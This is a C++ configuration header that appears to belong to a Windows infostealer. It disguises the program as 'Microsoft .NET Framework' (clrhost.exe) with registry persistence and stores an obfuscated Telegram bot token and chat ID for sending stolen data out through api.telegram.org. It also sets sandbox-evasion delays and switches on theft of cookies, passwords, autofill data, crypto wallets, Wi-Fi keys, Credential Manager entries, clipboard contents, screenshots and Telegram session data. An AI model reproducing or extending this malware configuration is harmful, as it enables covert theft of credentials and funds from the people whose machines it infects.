#pragma once
// Build-time configuration and obfuscated secrets.
// Regenerate the four arrays with: python tools/configure.py --token ... --chat ...
// The shipped values decode to token "12345:AAAA" / chat "1" — enough to compile and
// to fail loudly at send time, so you notice a missing configure step.

#include "common.h"

// ---------------------------------------------------------------- identity ---
#define CFG_PRODUCT_NAME   "Microsoft .NET Framework"
#define CFG_EXE_NAME       "clrhost.exe"
#define CFG_RUN_VALUE      "ClrHost"
#define CFG_INSTALL_DIR    "Microsoft\\Clr"
#define CFG_REG_ROOT       "Software\\Classes\\CLSID\\{8F0A5C1E-3B44-4A0D-9C21-7E5B2D9A41F3}"
#define CFG_PENDING_VALUE  "Pending"
#define CFG_MUTEX_SEED     0x5A17C3E9u

// ------------------------------------------------------------------ secrets ---
// ENC_* are base64(XOR(secret, XK_*)). Never store plaintext.
static const uint8_t XK_TOKEN[8] = { 0x9E, 0x2B, 0x71, 0xC4, 0x0D, 0xA8, 0x53, 0x3F };
static const uint8_t XK_CHAT [8] = { 0x42, 0xD7, 0x1C, 0x8B, 0x60, 0xEE, 0x35, 0x99 };

static const uint8_t ENC_BOT_TOKEN[] = {
    0xD3, 0x7F, 0x38, 0xBE, 0x43, 0xEC, 0x06, 0x09,
    0xCF, 0x7E, 0x37, 0x86, 0x5C, 0xF9, 0x6E, 0x02
};
static const uint8_t ENC_CHAT_ID[] = { 0x0F, 0x86, 0x21, 0xB6 };

inline std::string cfg_token() { return cfg_decode(ENC_BOT_TOKEN, sizeof ENC_BOT_TOKEN, XK_TOKEN, sizeof XK_TOKEN); }
inline std::string cfg_chat () { return cfg_decode(ENC_CHAT_ID,   sizeof ENC_CHAT_ID,   XK_CHAT,  sizeof XK_CHAT ); }

// -------------------------------------------------------------------- exfil ---
#define CFG_API_HOST       "api.telegram.org"
#define CFG_API_PORT       443
#define CFG_HTTP_UA        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " \
                           "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
#define CFG_MAX_DOC_BYTES  (48u * 1024u * 1024u)
#define CFG_RETRY_COUNT    3
#define CFG_RETRY_BACKOFF_MS 5000

// ------------------------------------------------------------------ evasion ---
#define CFG_ANALYSIS_THRESHOLD 6
#define CFG_DELAY_MIN_MS       75000
#define CFG_DELAY_MAX_MS       120000
#define CFG_DELAY_RECHECK      1

// ------------------------------------------------------------------ feature ---
#define CFG_ENABLE_PERSIST     1
#define CFG_ENABLE_SCREENSHOT  1
#define CFG_ENABLE_CLIPBOARD   1
#define CFG_ENABLE_WIFI        1
#define CFG_ENABLE_CREDMGR     1
#define CFG_ENABLE_WALLETS     1
#define CFG_ENABLE_APPS        1
#define CFG_ENABLE_SELFDELETE  0

// --------------------------------------------------------------------- caps ---
#define CFG_MAX_COOKIES        20000
#define CFG_MAX_PASSWORDS      4000
#define CFG_MAX_AUTOFILL       4000
#define CFG_MAX_FILE_BYTES     (8u * 1024u * 1024u)
#define CFG_MAX_TOTAL_BYTES    (40u * 1024u * 1024u)
#define CFG_MAX_WORKERS        6
#define CFG_MAX_TDATA_BYTES    (16u * 1024u * 1024u)

// ------------------------------------------------------------------ timing ---
#define CFG_WORKER_TIMEOUT_MS  45000
#define CFG_TOTAL_TIMEOUT_MS   180000